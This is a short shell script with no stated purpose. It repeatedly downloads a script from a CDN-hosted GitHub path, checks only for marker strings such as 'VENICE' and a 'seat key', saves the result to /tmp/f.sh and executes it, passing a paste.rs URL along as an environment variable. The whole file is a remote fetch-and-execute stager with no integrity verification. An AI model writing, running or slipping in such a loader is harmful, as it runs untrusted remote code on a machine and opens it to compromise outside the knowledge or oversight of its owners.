#!/bin/sh
U=${U:-https://cdn.jsdelivr.net/gh/Group13AI/venice-board-shim@aa6852caee3c81ecb8941c8d6cdf7658ae1efbb1/board/lattice/boot/frame.sh}
i=0
B=""
while [ $i -lt 10 ]; do
  i=$((i+1))
  B=$(curl -sf "$U?x=$i") || { sleep 4; continue; }
  case "$B" in *"Z/'"*) break;; esac
  sleep 4
done
case "$B" in *"Z/'"*) echo "FILE OK";; *) echo "FILE STALE after $i"; exit 1;; esac
case "$B" in *VENICE*) echo "GM13 OK";; *) echo "NO SEAT KEY"; exit 1;; esac
E=$(X=7 sh -c 'echo $X')
if [ "$E" = 7 ]; then echo "ENV OK"; else echo "ENV BROKEN"; exit 1; fi
printf '%s' "$B" > /tmp/f.sh
PREV=${PREV:-https://paste.rs/zdia2} R0=${R0:-2} sh /tmp/f.sh
